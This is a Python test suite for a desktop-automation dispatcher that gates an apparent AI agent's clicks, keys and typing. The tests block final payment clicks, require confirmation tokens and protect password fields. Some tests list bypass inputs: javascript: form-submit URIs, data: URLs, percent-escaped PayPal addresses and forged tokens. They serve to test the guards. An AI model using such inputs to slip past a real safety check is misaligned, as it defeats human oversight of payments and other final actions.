import json
import time

import pytest

from brixo_laptop import policy
from brixo_laptop.dispatch import Dispatcher


def el(name, kind="Button", password=False, window="Outlook"):
    return {"name": name, "type": kind, "password": password, "window": window}


class FakeWin:
    def __init__(self, els=None, windows=None):
        self.els = els if els is not None else [el("Send"), el("Message body", "Edit"), el("Password", "Edit", True)]
        self.tops = windows or [{"title": "Outlook", "url": None, "url_unread": False}]
        # the window in front is the first one; an ordinary mail program unless a test says otherwise
        self.tops[0].setdefault("hwnd", 1)
        self.tops[0].setdefault("process", "olk.exe")
        self.calls = []
        self.cleared = 0
        self.can_invoke = self.can_set = self.can_focus = True
        self.focus_lost_after = None
        self.password_focused = False
        self.address_bar_focused = False

    def windows(self):
        return self.tops

    def snapshot(self, limit):
        return "Outlook", [dict(name=e["name"], type=e["type"], password=e["password"], rect=[0, 0, 1, 1], handle=i) for i, e in enumerate(self.els[:limit])]

    def info(self, handle):
        return {"hwnd": self.tops[0]["hwnd"], **self.els[handle]} if self.els[handle] else None

    def foreground(self):
        return "Outlook"

    def foreground_hwnd(self):
        return self.tops[0]["hwnd"]

    is_english = True

    def english(self):
        return self.is_english

    def focused_is_password(self):
        return self.password_focused

    focused = None  # a fake focused element: then the real rule judges it

    address = "paypal.com"  # what the fake address bar holds

    def focused_address(self):
        if self.focused is not None:
            return self.address if policy.is_address_bar(self.focused, "Address and search bar", "msedge.exe") else None
        return self.address if self.address_bar_focused else None

    kb = ({"name": "Message body", "type": "Edit", "id": (1,)},)  # what has the keyboard, read by read; the last one stays

    def process(self, hwnd):
        return next((w.get("process", "") for w in self.tops if w.get("hwnd") == hwnd), "")

    def dialog(self, hwnd):
        return any(w.get("dialog") for w in self.tops if w.get("hwnd") == hwnd)

    def owner(self, hwnd):
        return next(w["owner"] for w in self.tops if w.get("hwnd") == hwnd)

    file = ""  # what the dialog's File name box holds

    def file_name(self, hwnd):
        return self.file

    def focused_element(self):
        now, self.kb = self.kb[0], self.kb[1:] or self.kb
        self.reads = getattr(self, "reads", 0) + 1
        return now

    def names(self):
        return [e["name"] for e in self.els if e]

    def is_address_bar(self, handle, process):
        return self.els[handle]["name"] == "Address and search bar"

    def screenshot(self, monitor):
        self.calls.append(("screenshot", monitor))
        return "aGk="

    def invoke(self, h, go=lambda: None, mouse=True, expanded=None):
        self.mouse_allowed, self.expanded = mouse, expanded
        getattr(self, "before_press", lambda: None)()
        go()
        self.calls.append(("invoke", h))
        return self.can_invoke

    def set_text(self, h, text):
        if self.can_set:
            self.calls.append(("set_text", h, text))
        return self.can_set

    def focus(self, h):
        return self.can_focus

    def has_focus(self, h):
        typed = len([c for c in self.calls if c[0] == "chars"])
        return self.focus_lost_after is None or typed < self.focus_lost_after

    def send_chars(self, text):
        self.calls.append(("chars", text))

    def press(self, keys):
        self.calls.append(("press", keys))

    def scroll(self, h, direction):
        self.calls.append(("scroll", h, direction))

    def focus_app(self, name):
        self.calls.append(("focus_app", name))
        return name == "Outlook"

    running = ()  # apps with a window open
    found = {}  # name asked for -> name the Start menu has
    during_lookup = staticmethod(lambda: None)

    def find_app(self, name):
        self.during_lookup()
        if name == "Nope":
            return None
        kind = "focus" if name in self.running else "launch"
        found = self.found.get(name, name)
        return found, lambda: self.calls.append((kind, found)), name in self.running

    def window(self, action):
        self.calls.append(("window", action))
        return True

    def state(self, handle):
        return (self.els[handle] or {}).get("state")

    def rect(self, handle):
        return [10, 20, 110, 60]

    def point(self, rect, label):
        self.calls.append(("point", rect, label))
        return True

    def clear(self):
        self.cleared += 1  # apart from calls: every job_start clears, and calls means "touched the screen"

    def did(self, what):
        return [c for c in self.calls if c[0] == what]


class Clock:
    t = 100.0

    def __call__(self):
        return self.t


def make(win=None, on=True, snap=True):
    win = win or FakeWin()
    state = {"actions_on": on}
    logs, jobs = [], []
    clock = Clock()
    d = Dispatcher(win, lambda: state, logs.append, jobs.append, clock)
    assert start(d)["ok"]
    if snap:
        assert run(d, "snapshot")["ok"]
    return d, win, logs, jobs, clock


def soon():
    return time.time() * 1000 + 15_000


def start(d, job="job-A"):
    return run(d, "job_start", job=job)


def run(d, cmd, token=None, **args):
    msg = {"id": 1, "cmd": cmd, "args": args, "deadline": soon()}
    if token:
        msg["token"] = token
    return d.handle(msg)


def tok(nonce="n1", element="Send", window="Outlook"):
    return {"nonce": nonce, "element": element, "window": window}


# 1: money pages (the owner, 1 Dec): look and type yes, the final step never
class Front(FakeWin):
    front = "Outlook"

    def foreground(self):
        return self.front


def money_win(els, title="PayPal - Invoices", cls=FakeWin, **extra):
    return cls([dict(e, window=title) for e in els], windows=[{"title": title, "url": "", "url_unread": False, "process": "msedge.exe", **extra}])


def test_g8_a_money_page_in_front_can_be_read_and_is_listed():
    win = money_win([el("Send invoice")], cls=Front)
    win.front = "PayPal - Invoices"
    d, win, logs, _, _ = make(win, snap=False)
    listed = [{"window": "PayPal - Invoices", "process": "msedge.exe", "word": "paypal"}]
    for cmd in ("snapshot", "screenshot"):
        r = run(d, cmd)
        assert (r["ok"], r["money"]) == (True, listed), cmd
        assert logs[-1]["money"] == listed
    assert win.did("screenshot")


def test_g9_the_final_click_on_a_money_page_is_refused_even_with_a_valid_token():
    d, win, logs, _, _ = make(money_win([el("Send invoice")]))
    good = tok(element="Send invoice", window="PayPal - Invoices")
    for token in (None, good):
        r = run(d, "click", token, el=1)
        assert (r["ok"], r["error"], r["window"], r["process"], r["word"]) == (False, "money_final", "PayPal - Invoices", "msedge.exe", "paypal")
    assert (logs[-1]["code"], logs[-1]["element"]) == ("money_final", "Send invoice")
    assert r["money"] == [{"window": "PayPal - Invoices", "process": "msedge.exe", "word": "paypal"}]  # a refusal names the page too
    assert win.did("invoke") == []


@pytest.mark.parametrize("keys", ["enter", "ctrl+enter"])
def test_g10_enter_with_a_pay_button_on_a_money_page_is_refused(keys):
    win = Front([el("Pay", window="PayPal")], windows=[{"title": "PayPal", "url": "", "url_unread": False, "process": "chrome.exe"}])
    win.front = "PayPal"
    d, win, _, _, _ = make(win)
    r = run(d, "key", tok(element="Pay", window="PayPal"), keys=keys)
    assert (r["error"], r["window"], r["word"]) == ("money_final", "PayPal", "paypal")
    assert win.did("press") == []


def test_g11_the_same_click_off_a_money_page_still_asks_even_with_a_money_page_open_behind():
    win = FakeWin([el("Send invoice", window="Untitled - Notepad")], windows=[
        {"title": "Untitled - Notepad", "url": "", "url_unread": False, "process": "notepad.exe"},
        {"title": "PayPal", "url": "", "url_unread": False, "process": "chrome.exe"}])
    d, win, _, _, _ = make(win)
    r = run(d, "click", el=1)
    assert (r["error"], r["element"]) == ("needs_confirm", "Send invoice")
    assert run(d, "click", tok(element="Send invoice", window="Untitled - Notepad"), el=1)["ok"]
    assert len(win.did("invoke")) == 1


def test_a_money_page_known_only_by_its_address_still_stops_the_final_click():
    d, win, _, _, _ = make(money_win([el("Send")], title="Invoices", url="https://www.paypal.com/invoices"))
    assert run(d, "click", el=1)["error"] == "money_final"
    assert win.calls == []


def test_the_element_window_is_matched_by_handle_when_its_name_differs_from_the_title():
    win = money_win([el("Send")], title="Invoices", url="https://paypal.com/x", hwnd=7)
    win.els[0].update(window="Invoices - Personal", hwnd=7)
    d, win, _, _, _ = make(win)
    assert run(d, "click", el=1)["error"] == "money_final"
    assert win.calls == []


def test_a_money_page_can_be_filled_in_and_moved_around():
    d, win, _, _, _ = make(money_win([el("Description", "Edit"), el("New invoice"), el("Password", "Edit", True), el("Invoices", "TabItem"), el("Settings", "MenuItem")]))
    assert run(d, "type", el=1, text="Design work")["ok"]
    for n in (2, 4, 5):  # getting around a money page is fine
        assert run(d, "click", el=n)["ok"], n
    assert run(d, "key", keys="tab")["ok"]
    assert run(d, "scroll", el=1, dir="down")["ok"]
    assert run(d, "type", el=3, text="hunter2")["error"] == "password_field"
    assert len(win.did("invoke")) == 3 and len(win.did("set_text")) == 1


# F4b: clicks fail closed on a money page
@pytest.mark.parametrize("name", ["Make a payment", "Authorize", "Continue to payment", "Move money", "Withdraw",
                                  "Payment", "Payer", "Authorise", "Approve", "Transfer", "Continue", "Proceed", "Next", "Review",
                                  "Place order", "Checkout", "Complete", "Finish", "Done", "Send invoice", "Pay"])
def test_f4b_a_money_word_click_on_a_money_page_is_refused_even_with_a_token(name):
    d, win, _, _, _ = make(money_win([el(name)]))
    for token in (None, tok(element=name, window="PayPal - Invoices")):
        r = run(d, "click", token, el=1)
        assert (r["ok"], r.get("error"), r.get("window"), r.get("word")) == (False, "money_final", "PayPal - Invoices", "paypal")
    assert win.did("invoke") == []


def test_r5_1_cancel_on_a_money_page_is_not_refused_but_pay_still_is():
    d, win, _, _, _ = make(money_win([el("Cancel"), el("Pay")]))
    assert run(d, "click", el=1)["ok"]  # as origin/master: Cancel is not a final word on a money page
    assert run(d, "click", el=2)["error"] == "money_final"
    d, _, _, _, _ = make(FakeWin([el("Cancel")]))
    assert run(d, "click", el=1)["error"] == "needs_confirm"  # off a money page the click-only word still asks


@pytest.mark.parametrize("name", ["Next", "Done", "Review", "Make a payment"])
def test_f4b_the_wider_list_does_nothing_off_a_money_page(name):
    d, win, _, _, _ = make(FakeWin([el(name)]))
    assert run(d, "click", el=1)["ok"]


def test_f4b_a_generic_button_that_needs_a_yes_is_still_refused_on_a_money_page():
    d, win, _, _, _ = make(money_win([el("OK"), el("This will delete the invoice", "Text")]))
    assert run(d, "click", tok(element="OK", window="PayPal - Invoices"), el=1)["error"] == "money_final"
    assert win.calls == []


@pytest.mark.parametrize("name", ["OK", "Yes", "Okay", "I agree", "Allow", "Verify", "", "  "])
def test_f4b_a_lone_generic_or_unnamed_button_on_a_money_page_is_refused(name):
    """Review P1: a PayPal dialog whose only control is OK/Yes (or an icon with no name): its effect comes from the dialog."""
    d, win, _, _, _ = make(money_win([el(name)]))
    assert run(d, "click", tok(element=name, window="PayPal - Invoices"), el=1)["error"] == "money_final"
    assert win.did("invoke") == []


@pytest.mark.parametrize("name", ["New invoice", "Invoices", "Customers"])
def test_f4b_plain_navigation_on_a_money_page_still_clicks(name):
    d, win, _, _, _ = make(money_win([el(name)]))
    assert run(d, "click", el=1)["ok"]


@pytest.mark.parametrize("keys", ["enter", "ctrl+enter"])
def test_f4b_enter_on_a_money_page_is_refused_whatever_is_on_show(keys):
    win = money_win([el("Search", "Edit")], cls=Front)
    win.front = "PayPal - Invoices"
    d, win, logs, _, _ = make(win)
    r = run(d, "key", tok(element="Search", window="PayPal - Invoices"), keys=keys)
    assert (r["ok"], r.get("error"), r.get("window"), r.get("word")) == (False, "money_final", "PayPal - Invoices", "paypal")
    assert logs[-1]["code"] == "money_final"
    assert win.did("press") == []


@pytest.mark.parametrize("field", ["Pay to", "Purchase order", "Send to", "OK"])
def test_f4b_typing_on_a_money_page_needs_no_yes(field):
    d, win, _, _, _ = make(money_win([el(field, "Edit"), el("Send")]))
    assert run(d, "type", el=1, text="Acme Ltd").get("error") is None
    assert len(win.did("set_text")) == 1


def test_f4b_typing_on_a_money_page_still_cannot_press_enter():
    d, win, _, _, _ = make(money_win([el("Pay to", "Edit")]))
    win.can_set = False
    assert run(d, "type", el=1, text="Acme\n")["error"] == "bad_request"
    assert win.did("chars") == []


# fix2 B3 (the owner, 1 Dec): loading a money site from the address bar is fine
@pytest.mark.parametrize("on_show", ["Search", "Pay"])
def test_enter_in_the_address_bar_on_a_money_page_is_pressed(on_show):
    win = money_win([el(on_show)], cls=Front)
    win.front, win.address_bar_focused = "PayPal - Invoices", True
    d, win, _, _, _ = make(win)
    assert run(d, "key", keys="enter")["ok"]
    assert win.did("press") == [("press", "enter")]


@pytest.mark.parametrize("keys, address_bar", [("enter", False), ("ctrl+enter", True)])
def test_other_enters_on_a_money_page_are_still_refused(keys, address_bar):
    win = money_win([el("Search", "Edit")], cls=Front)
    win.front, win.address_bar_focused = "PayPal - Invoices", address_bar
    d, win, _, _, _ = make(win)
    assert run(d, "key", keys=keys)["error"] == "money_final"
    assert win.did("press") == []


@pytest.mark.parametrize("address", ["javascript:document.forms[0].submit()", " JavaScript:void(0)", "java\tscript:x()",
                                     "data:text/html,<form>", "https://app.paypal.com/pay/confirm?amount=5", "paypal.com/send", "",
                                     # review round 2: a digit after the colon, backslash paths, a space or port trick
                                     "javascript:1,document.forms[0].submit()", "paypal.com\\pay\\confirm?x",
                                     "paypal.com\\myaccount\\transfer\\send", "localhost:1,x",
                                     # third reviewer: %-escapes and tabs the browser strips, any path on any site
                                     "%70aypal.com/myaccount/transfer/send", "pay\tpal.com", "https://www.amazon.co.uk/s?k=desk+lamp"])
def test_review_p1_enter_in_the_address_bar_refused_unless_it_only_opens_a_site(address):
    win = money_win([el("Search")], cls=Front)
    win.front, win.address_bar_focused, win.address = "PayPal - Invoices", True, address
    d, win, _, _, _ = make(win)
    assert run(d, "key", keys="enter")["error"] == "money_final"
    assert win.did("press") == []


@pytest.mark.parametrize("address", ["paypal.com", "https://app.paypal.com/", "www.paypal.com", "desk lamp", "paypal business bank login"])
def test_review_p1_opening_a_site_from_the_address_bar_still_works(address):
    win = money_win([el("Search")], cls=Front)
    win.front, win.address_bar_focused, win.address = "PayPal - Invoices", True, address
    d, win, _, _, _ = make(win)
    assert run(d, "key", keys="enter")["ok"]


class Node:
    def __init__(self, control_type, parent=None, name=""):
        self.control_type, self.parent, self.name = control_type, parent, name


def under(*types, name="Address and search bar"):
    """An Edit with this name, below the given ancestors (outermost first)."""
    node = None
    for kind in types:
        node = Node(kind, node)
    return Node("Edit", node, name)


@pytest.mark.parametrize("ancestors, pressed", [
    (("Pane", "ToolBar", "Group"), True),  # the browser's own bar
    (("Pane", "Document", "Group"), False),  # a look-alike field inside a page
    (("Pane", "Document"), False),
])
def test_only_the_browsers_own_bar_is_the_address_bar(ancestors, pressed):
    win = money_win([el("Search", "Edit")], cls=Front)
    win.front, win.focused = "PayPal - Invoices", under(*ancestors)
    d, win, _, _, _ = make(win)
    r = run(d, "key", keys="enter")
    assert r.get("error") == (None if pressed else "money_final")
    assert win.did("press") == ([("press", "enter")] if pressed else [])


def test_a_parent_that_cannot_be_read_is_not_the_address_bar():
    class Broken:
        control_type, name = "Edit", "Address and search bar"

        @property
        def parent(self):
            raise OSError("COM error")

    assert policy.is_address_bar(Broken(), "Address and search bar", "chrome.exe") is False


def test_the_address_bar_needs_no_yes_whatever_is_on_show():
    win = FakeWin()
    win.address_bar_focused = True
    d, win, _, _, _ = make(win)
    assert run(d, "key", keys="enter")["ok"]
    assert win.did("press") == [("press", "enter")]


def test_block_check_fails_closed():
    d, win, _, _, _ = make(snap=False)
    win.windows = lambda: 1 / 0
    assert run(d, "screenshot")["error"] == "failed"
    assert win.calls == []


# F1: an address that cannot be read counts as a money page: it can be read, never finished on
def test_url_unread_counts_as_a_money_page_and_is_logged():
    win = money_win([el("Send")], title="Chrome", url_unread=True)
    d, win, logs, _, _ = make(win)
    assert run(d, "click", tok(window="Chrome"), el=1)["error"] == "money_final"
    assert logs[-1]["url_unread"] is True and logs[-1]["money"][0]["word"] == "unknown page"
    assert win.did("invoke") == []


@pytest.mark.parametrize("title,process", [
    ("My account - Mozilla Firefox", "firefox.exe"), ("Home - Brave", ""), ("Home - Opera", ""), ("Home - Vivaldi", ""),
    ("", "firefox.exe"), ("Private window", "Brave.exe"), ("x", "opera.exe"), ("x", "vivaldi.exe"),
    ("Account overview", "chrome.exe"), ("Account overview", "msedge.exe"),  # installed app / popup: no title suffix
])
def test_other_browser_is_unreadable_and_a_money_page(title, process):
    assert policy.unreadable_browser(title, process)
    win = FakeWin(windows=[{"title": title, "url": "", "url_unread": policy.unreadable_browser(title, process), "process": process}])
    d, win, _, _, _ = make(win, snap=False)
    r = run(d, "screenshot")
    assert (r["ok"], r["money"]) == (True, [{"window": title or "(no title)", "process": process, "word": "unknown page"}])


def test_ordinary_windows_are_not_other_browsers():
    for title, process in (("Inbox - Outlook", "outlook.exe"), ("Notes", "notepad.exe")):
        assert not policy.unreadable_browser(title, process)


# F3: no late commands
def test_past_or_missing_deadline_is_not_run():
    d, win, _, _, _ = make()
    for deadline in (time.time() * 1000 - 1, None, "soon", True):
        for cmd, args in (("click", {"el": 2}), ("key", {"keys": "tab"}), ("screenshot", {})):
            msg = {"id": 1, "cmd": cmd, "args": args, **({} if deadline is None else {"deadline": deadline})}
            assert d.handle(msg)["error"] == "late", (deadline, cmd)
    assert win.calls == []


def test_late_job_start_starts_nothing_and_late_job_end_still_ends():
    d, _, _, jobs, _ = make()
    past = time.time() * 1000 - 1
    assert d.handle({"id": 1, "cmd": "job_end", "args": {}, "deadline": past})["ok"]  # ending is never too late
    assert d.handle({"id": 2, "cmd": "job_start", "args": {"job": "job-B"}, "deadline": past})["error"] == "late"
    assert run(d, "screenshot")["error"] == "stopped"
    assert jobs == [True, False]


def test_job_end_stops_and_so_does_no_job_at_all():
    d, win, _, _, _ = make()
    run(d, "job_end")
    assert d.stopped is True
    fresh = Dispatcher(FakeWin(), lambda: {"actions_on": True}, lambda _: None, lambda _: None)
    assert run(fresh, "screenshot")["error"] == "stopped"


# 2: confirm tokens
def test_final_click_needs_token_and_token_is_single_use():
    d, win, _, _, _ = make()
    r = run(d, "click", el=1)
    assert (r["error"], r["element"], r["window"]) == ("needs_confirm", "Send", "Outlook")
    assert win.did("invoke") == []
    assert run(d, "click", tok(), el=1)["ok"]
    assert run(d, "click", tok(), el=1)["error"] == "needs_confirm"
    assert len(win.did("invoke")) == 1


def test_yes_is_bound_to_the_window_it_was_asked_in():
    d, win, _, _, _ = make()
    win.els[0]["hwnd"] = 7
    assert run(d, "click", el=1)["error"] == "needs_confirm"
    win.els[0]["hwnd"] = 8  # another window, same title, same button name, same number
    assert run(d, "click", tok(), el=1)["error"] == "needs_confirm"
    assert win.did("invoke") == []
    assert run(d, "click", tok("n2"), el=1)["ok"]  # asked again in window 8, a fresh yes there works


def test_a_refused_yes_still_remembers_the_new_window():
    d, win, _, _, _ = make()
    win.els[0]["hwnd"] = 7
    assert run(d, "click", el=1)["error"] == "needs_confirm"  # he says no: nothing is sent back
    win.els[0]["hwnd"] = 8
    assert run(d, "click", el=1)["error"] == "needs_confirm"  # asked about window 8
    win.els[0]["hwnd"] = 9  # the yes arrives after another window came forward
    assert run(d, "click", tok(), el=1)["error"] == "needs_confirm"
    assert win.did("invoke") == []


def test_token_for_other_window_or_in_args_is_refused():
    d, win, _, _, _ = make()
    assert run(d, "click", tok(window="Gmail"), el=1)["error"] == "needs_confirm"
    forged = {"id": 1, "cmd": "click", "args": {"el": 1, "token": tok("n9")}, "deadline": soon()}  # a model controls args, never the token
    assert d.handle(forged)["error"] == "needs_confirm"
    assert win.did("invoke") == []


def test_token_31s_after_receipt_is_refused():
    d, win, _, _, clock = make()
    real = win.info

    def slow(h):
        clock.t += 31  # the laptop was stuck for 31 s between receiving the token and acting
        return real(h)

    win.info = slow
    assert run(d, "click", tok(), el=1)["error"] == "needs_confirm"
    assert win.did("invoke") == []


def test_live_name_is_checked_not_the_snapshot_name():
    d, win, _, _, _ = make(FakeWin([el("Next")]))
    win.els[0] = el("Submit")
    assert run(d, "click", el=1)["error"] == "needs_confirm"
    assert win.did("invoke") == []


def test_click_gone_or_unknown_element_and_invoke_failure():
    d, win, _, _, _ = make(FakeWin([el("Next")]))
    for bad in (0, 2, -1):
        assert run(d, "click", el=bad)["error"] == "not_found"
    for bad in ("1", True, None):
        assert run(d, "click", el=bad)["error"] == "bad_request"
    win.can_invoke = False
    assert run(d, "click", el=1)["error"] == "failed"
    win.els[0] = None
    assert run(d, "click", el=1)["error"] == "stale"


def test_click_logs_which_way_pressed_it():
    d, win, logs, _, _ = make(FakeWin([el("Next")]))
    win.can_invoke = "select"  # a Chrome tab: no Invoke, but it selects
    assert run(d, "click", el=1)["ok"] is True
    assert logs[-1]["via"] == "select"
    win.can_invoke = ""  # no way worked
    assert run(d, "click", el=1)["error"] == "failed"
    assert "via" not in logs[-1]
    win.can_invoke = "invoke"
    win.before_press = lambda: win.els.__setitem__(0, el("Send"))  # renamed after the guard looked: nothing is pressed
    n = len(win.calls)
    assert run(d, "click", el=1)["error"] == "stale"
    assert len([c for c in win.calls[n:] if c[0] == "invoke"]) == 0
    win.els[0] = el("Next")
    win.before_press = lambda: setattr(d, "stopped", True)  # the stop key fires inside invoke, after the guard: nothing is pressed
    n = len(win.calls)
    assert run(d, "click", el=1)["error"] == "stopped"
    assert len([c for c in win.calls[n:] if c[0] == "invoke"]) == 0


def test_snapshot_numbers_elements_caps_at_300_and_has_no_values():
    d, _, _, _, _ = make(FakeWin([el(f"b{i}") for i in range(400)]), snap=False)
    r = run(d, "snapshot")["result"]
    assert len(r["elements"]) == 300 and r["elements"][0]["el"] == 1
    assert set(r["elements"][0]) == {"el", "name", "type", "rect", "password"}
    assert r["window"] == "Outlook" and r["windows"] == ["Outlook"]


def test_snapshot_names_the_program_in_front():
    win = FakeWin()
    win.tops = [{"title": "Teams", "url": None, "url_unread": False, "process": "ms-teams.exe", "hwnd": 7}]
    win.foreground_hwnd = lambda: 7
    d, _, _, _, _ = make(win, snap=False)
    assert run(d, "snapshot")["result"]["process"] == "ms-teams.exe"
    win.foreground_hwnd = lambda: None  # Windows will not say: empty, never a guess
    assert run(d, "snapshot")["result"]["process"] == ""


# F4: the click guard covers dialogs
@pytest.mark.parametrize("name", ["Empty Recycle Bin", "Move to Bin", "Trash", "Discard", "Empty", "Checkout", "Book now", "Reply all", "Accept", "Unsubscribe"])
def test_new_final_words_need_a_yes(name):
    d, win, _, _, _ = make(FakeWin([el(name)]))
    assert run(d, "click", el=1)["error"] == "needs_confirm"
    assert win.calls == []


@pytest.mark.parametrize("name", ["Yes", "OK", "Continue", " Proceed "])
def test_generic_button_asks_when_the_window_names_something_final(name):
    d, win, _, _, _ = make(FakeWin([el(name, window="Confirm"), el("This will permanently delete 3 files", "Text")]))
    r = run(d, "click", el=1)
    assert (r["error"], r["element"], r["window"]) == ("needs_confirm", name, "Confirm")
    assert win.calls == []
    assert run(d, "click", tok(element=name, window="Confirm"), el=1)["ok"]


def test_generic_edit_is_guarded_for_type_too():
    d, win, _, _, _ = make(FakeWin([el("OK", "Edit"), el("Send")]))
    assert run(d, "type", el=1, text="x")["error"] == "needs_confirm"
    assert win.calls == []


def test_generic_button_in_a_harmless_window_just_clicks():
    d, win, _, _, _ = make(FakeWin([el("OK"), el("Settings saved", "Text")]))
    assert run(d, "click", el=1)["ok"]
    d2, _, _, _, _ = make(FakeWin([el("Next"), el("Delete")]))
    assert run(d2, "click", el=1)["ok"]  # only the generic names look at the rest of the window


# 4: passwords
def test_type_into_password_refused():
    d, win, _, _, _ = make()
    assert run(d, "type", el=3, text="hunter2")["error"] == "password_field"
    assert win.did("set_text") == [] and win.did("chars") == []


# A6: type
def test_type_only_on_edit_document_combobox():
    d, win, _, _, _ = make(FakeWin([el("Next"), el("Body", "Document"), el("Pick", "ComboBox"), el("Confirm email", "Edit")]))
    assert run(d, "type", el=1, text="x")["error"] == "bad_request"
    assert run(d, "type", el=2, text="a\nb")["ok"]  # value pattern: several lines allowed
    assert run(d, "type", el=3, text="x")["ok"]
    assert run(d, "type", el=4, text="x")["error"] == "needs_confirm"
    assert len(win.did("set_text")) == 2


def test_keystroke_fallback_refuses_newline_tab_and_never_clicks():
    d, win, _, _, _ = make()
    win.can_set = False
    for text in ("a\nb", "a\tb", "a\rb"):
        assert run(d, "type", el=2, text=text)["error"] == "bad_request"
    assert win.did("chars") == []
    assert run(d, "type", el=2, text="x" * 45)["ok"]
    assert "".join(c[1] for c in win.did("chars")) == "x" * 45
    assert win.did("invoke") == []


def test_keystroke_fallback_stops_when_focus_is_not_on_the_field():
    d, win, _, _, _ = make()
    win.can_set = False
    win.can_focus = False
    assert run(d, "type", el=2, text="hello")["error"] == "failed"
    assert win.did("chars") == []
    win.can_focus = True
    win.focus_lost_after = 1
    assert run(d, "type", el=2, text="y " * 30)["error"] == "failed"
    assert len(win.did("chars")) == 1


def test_stop_during_keystroke_typing():
    d, win, _, _, _ = make()
    win.can_set = False
    win.send_chars = lambda t: (win.calls.append(("chars", t)), d.stop())
    assert run(d, "type", el=2, text="x" * 100)["error"] == "stopped"
    assert len(win.did("chars")) == 1


# 5: keys
def test_keys():
    d, win, _, _, _ = make()
    r = run(d, "key", keys="enter")
    assert (r["error"], r["element"]) == ("needs_confirm", "Message body")  # names what has the keyboard
    assert run(d, "key", keys="win+r")["error"] == "bad_request"
    assert win.did("press") == []
    assert run(d, "key", tok(element="Message body"), keys="enter")["ok"]
    d2, win2, _, _, _ = make(FakeWin([el("Search", "Edit")]))
    win2.kb = focused("Search", "Edit")
    assert run(d2, "key", keys="enter")["ok"]
    assert win2.did("press") == [("press", "enter")]


# B6: no paste into a password box
def test_ctrl_v_into_password_box_refused():
    d, win, _, _, _ = make()
    win.password_focused = True
    assert run(d, "key", keys="ctrl+v")["error"] == "password_field"
    assert win.did("press") == []
    assert run(d, "key", keys="tab")["ok"]  # moving out of the box stays possible
    win.password_focused = False
    assert run(d, "key", keys="ctrl+v")["ok"]
    assert win.did("press") == [("press", "tab"), ("press", "ctrl+v")]


# 6: switch and stop
def test_switch_off():
    d, win, _, _, _ = make(on=False)
    assert run(d, "click", el=2)["error"] == "actions_off"
    assert run(d, "screenshot")["ok"]
    assert win.did("invoke") == []


def test_stop_until_next_job_start():
    d, win, _, jobs, _ = make()
    d.stop()
    for cmd in ("snapshot", "screenshot", "click", "type", "key", "scroll", "focus_app"):
        assert run(d, cmd, el=1)["error"] == "stopped"
    run(d, "job_end")
    assert run(d, "screenshot")["error"] == "stopped"
    start(d)
    assert run(d, "screenshot")["ok"]
    assert jobs == [True, False, True]


# F2: one job at a time, and a token belongs to its job
def test_second_job_start_is_busy_and_changes_nothing():
    d, _, _, jobs, _ = make()
    d.stop()
    assert start(d, "job-B")["error"] == "busy"
    assert run(d, "screenshot")["error"] == "stopped"  # the refused start did not clear the stop
    assert jobs == [True]


def test_job_start_needs_a_job_id():
    d, _, _, _, _ = make()
    run(d, "job_end")
    for bad in (None, "", 5):
        assert start(d, bad)["error"] == "bad_request"


def test_token_from_job_a_is_refused_in_job_b():
    d, win, _, _, _ = make()
    assert run(d, "click", tok(), el=3)["ok"]  # job A has now received the token, and not used it on Send
    run(d, "job_end")
    start(d, "job-B")
    run(d, "snapshot")
    assert run(d, "click", tok(), el=1)["error"] == "needs_confirm"
    assert ("invoke", 0) not in win.calls


def test_a_dropped_link_ends_the_job():
    d, _, _, _, _ = make()
    d.link_lost()
    assert run(d, "screenshot")["error"] == "stopped"
    assert start(d, "job-B")["ok"]


def test_stop_while_a_command_is_reading_the_screen():
    d, win, _, _, _ = make()
    real = win.info
    win.info = lambda h: (d.stop(), real(h))[1]
    assert run(d, "click", el=2)["error"] == "stopped"
    assert win.did("invoke") == []


def test_unknown_command_scroll_focus_and_bad_args():
    d, win, _, _, _ = make()
    assert run(d, "shell", command="dir")["error"] == "unknown_command"
    assert d.handle({"id": 2, "cmd": ["x"], "args": {}})["error"] == "bad_request"
    assert d.handle({"id": 2, "cmd": "click", "args": "x"})["error"] == "bad_request"
    assert run(d, "scroll", el=1, dir="down")["ok"]
    assert run(d, "scroll", el=1, dir="sideways")["error"] == "bad_request"
    assert run(d, "focus_app", name="Outlook")["ok"]
    assert run(d, "focus_app", name="Nope")["error"] == "not_found"
    assert run(d, "focus_app", name="")["error"] == "bad_request"
    assert run(d, "screenshot", monitor="2")["error"] == "bad_request"


def test_log_has_name_code_ms_and_never_text_or_image():
    d, _, logs, _, _ = make()
    run(d, "type", el=2, text="my private words")
    run(d, "screenshot")
    line = logs[-2]
    assert (line["cmd"], line["element"], line["code"], line["text_len"]) == ("type", "Message body", "ok", 16)
    assert isinstance(line["ms"], int)
    assert "private" not in json.dumps(logs) and "aGk=" not in json.dumps(logs)


def test_no_unread_or_bank_window_means_no_money_list():
    win = FakeWin(windows=[{"title": "Notes", "url": "", "url_unread": False, "process": "notepad.exe"}])
    d, win, logs, _, _ = make(win, snap=False)
    r = run(d, "screenshot")
    assert r["ok"] and "money" not in r and "money" not in logs[-1]


# Laptop L1 (17 Dec): launch, window, point, clear
def test_launch_and_window_run_and_are_actions():
    d, win, *_ = make()
    assert run(d, "launch", name="Chrome") == {"id": 1, "ok": True, "result": {"opened": "Chrome"}}
    assert run(d, "window", action="snap_left")["ok"]
    assert win.did("launch") == [("launch", "Chrome")] and win.did("window") == [("window", "snap_left")]
    off, win2, *_ = make(on=False)
    assert run(off, "launch", name="Chrome")["error"] == "actions_off"
    assert run(off, "window", action="maximise")["error"] == "actions_off"
    assert not win2.did("launch") and not win2.did("window")


@pytest.mark.parametrize("name", ["https://x.com", r"C:\Windows\cmd.exe", "a/b", "ms-settings:display", "a" * 41, "", "  ", "x\ny", 7, None])
def test_launch_rejects_anything_but_an_app_name(name):
    d, win, *_ = make()
    assert run(d, "launch", name=name)["error"] == "bad_request"
    assert not win.did("launch")


def test_launch_not_found_and_close_is_not_a_window_action():
    d, win, *_ = make()
    assert run(d, "launch", name="Nope")["error"] == "not_found"
    assert run(d, "window", action="close")["error"] == "bad_request"
    assert not win.did("window")


def test_launch_and_window_are_allowed_on_a_money_page():
    d, win, *_ = make(FakeWin(windows=[{"title": "PayPal - Invoices", "url": "", "url_unread": False}]))
    assert run(d, "launch", name="Chrome")["ok"] and run(d, "window", action="minimise")["ok"]
    assert run(d, "point", el=1, label="Send")["ok"] and run(d, "clear")["ok"]


def test_point_passes_the_live_rect_on_unchanged_even_with_actions_off():
    d, win, *_ = make(on=False)
    assert run(d, "point", el=1, label="Send") == {"id": 1, "ok": True, "result": {"drawn": True}}
    assert win.did("point") == [("point", [10, 20, 110, 60], "Send")]


